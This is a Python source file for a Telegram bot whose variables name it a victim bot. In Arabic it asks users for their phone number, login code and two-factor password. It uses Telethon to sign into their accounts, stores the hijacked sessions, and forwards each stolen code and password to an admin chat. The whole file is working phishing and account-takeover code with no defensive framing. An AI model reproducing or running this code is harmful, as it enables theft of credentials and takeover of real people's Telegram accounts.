import asyncio
import os
import re

from aiogram import Bot, Dispatcher, F
from aiogram.filters import CommandStart
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import Message

from telethon import TelegramClient
from telethon.errors import (
    SessionPasswordNeededError,
    PhoneCodeInvalidError,
    PhoneCodeExpiredError,
    PhoneNumberInvalidError,
)

import config

os.makedirs(config.SESSIONS_DIR, exist_ok=True)

victim_bot = Bot(token=config.VICTIM_BOT_TOKEN)
admin_bot = Bot(token=config.ADMIN_BOT_TOKEN)
dp = Dispatcher(storage=MemoryStorage())


class Flow(StatesGroup):
    waiting_phone = State()
    waiting_code = State()
    waiting_2fa = State()


def session_path(user_id: int) -> str:
    return os.path.join(config.SESSIONS_DIR, f"u_{user_id}")


def normalize_phone(raw: str) -> str:
    raw = raw.strip().replace(" ", "").replace("-", "")
    if raw.startswith("00"):
        raw = "+" + raw[2:]
    elif raw.startswith("0") and not raw.startswith("+"):
        raw = "+" + raw
    return raw


async def notify_admin(text: str):
    try:
        await admin_bot.send_message(config.ADMIN_ID, text)
    except Exception:
        pass


@dp.message(CommandStart())
async def start(msg: Message, state: FSMContext):
    await state.clear()
    await state.set_state(Flow.waiting_phone)
    await msg.answer(
        "👋 أهلاً بك.\n\n"
        "أرسل رقم هاتفك مع رمز الدولة (مثال: +9665xxxxxxxx) للحصول على رمز التحقق."
    )


@dp.message(Flow.waiting_phone)
async def get_phone(msg: Message, state: FSMContext):
    phone = normalize_phone(msg.text or "")
    if not re.match(r"^\+\d{7,15}$", phone):
        await msg.answer("❌ رقم غير صالح. أرسله بصيغة دولية مثل +9665xxxxxxxx")
        return

    await msg.answer("⏳ جاري إرسال الرمز...")

    client = TelegramClient(session_path(msg.from_user.id), config.API_ID, config.API_HASH)
    try:
        await client.connect()
        sent = await client.send_code_request(phone)
        await state.update_data(
            phone=phone,
            phone_hash=sent.phone_code_hash,
        )
        await state.set_state(Flow.waiting_code)
        await msg.answer("📩 تم إرسال الرمز. أرسله الآن (قد يصل داخل تطبيق تيليجرام نفسه).")
        await notify_admin(f"📱 رقم جديد: {phone}\n👤 {msg.from_user.id} | @{msg.from_user.username}")
    except PhoneNumberInvalidError:
        await msg.answer("❌ الرقم غير صحيح.")
    except Exception as e:
        await msg.answer(f"⚠️ خطأ: {e}")
    finally:
        await client.disconnect()


@dp.message(Flow.waiting_code)
async def get_code(msg: Message, state: FSMContext):
    code = (msg.text or "").strip().replace(" ", "")
    data = await state.get_data()
    phone = data["phone"]
    phone_hash = data["phone_hash"]

    client = TelegramClient(session_path(msg.from_user.id), config.API_ID, config.API_HASH)
    try:
        await client.connect()
        try:
            await client.sign_in(phone=phone, code=code, phone_code_hash=phone_hash)
        except SessionPasswordNeededError:
            await state.set_state(Flow.waiting_2fa)
            await msg.answer("🔐 الحساب محمي بكلمة مرور (2FA). أرسلها الآن.")
            await notify_admin(f"🔐 {phone} يحتاج 2FA | كود: {code}")
            return

        await notify_admin(f"✅ تم الدخول!\n📱 {phone}\n🔑 كود: {code}")
        await msg.answer("✅ تم التحقق بنجاح.")
        await state.clear()
    except PhoneCodeInvalidError:
        await msg.answer("❌ الرمز غير صحيح. جرّب مرة ثانية.")
    except PhoneCodeExpiredError:
        await msg.answer("⌛️ انتهت صلاحية الرمز. أعد إرسال رقمك.")
        await state.set_state(Flow.waiting_phone)
    except Exception as e:
        await msg.answer(f"⚠️ خطأ: {e}")
    finally:
        await client.disconnect()


@dp.message(Flow.waiting_2fa)
async def get_2fa(msg: Message, state: FSMContext):
    password = (msg.text or "").strip()
    data = await state.get_data()
    phone = data["phone"]

    client = TelegramClient(session_path(msg.from_user.id), config.API_ID, config.API_HASH)
    try:
        await client.connect()
        await client.sign_in(password=password)
        await notify_admin(f"✅ تم الدخول بـ 2FA!\n📱 {phone}\n🔒 كلمة: {password}")
        await msg.answer("✅ تم التحقق بنجاح.")
        await state.clear()
    except Exception as e:
        await msg.answer(f"⚠️ كلمة مرور خاطئة أو خطأ: {e}")
    finally:
        await client.disconnect()


async def main():
    await admin_bot.delete_webhook(drop_pending_updates=True)
    await victim_bot.delete_webhook(drop_pending_updates=True)
    await dp.start_polling(victim_bot)


if __name__ == "__main__":
    asyncio.run(main())
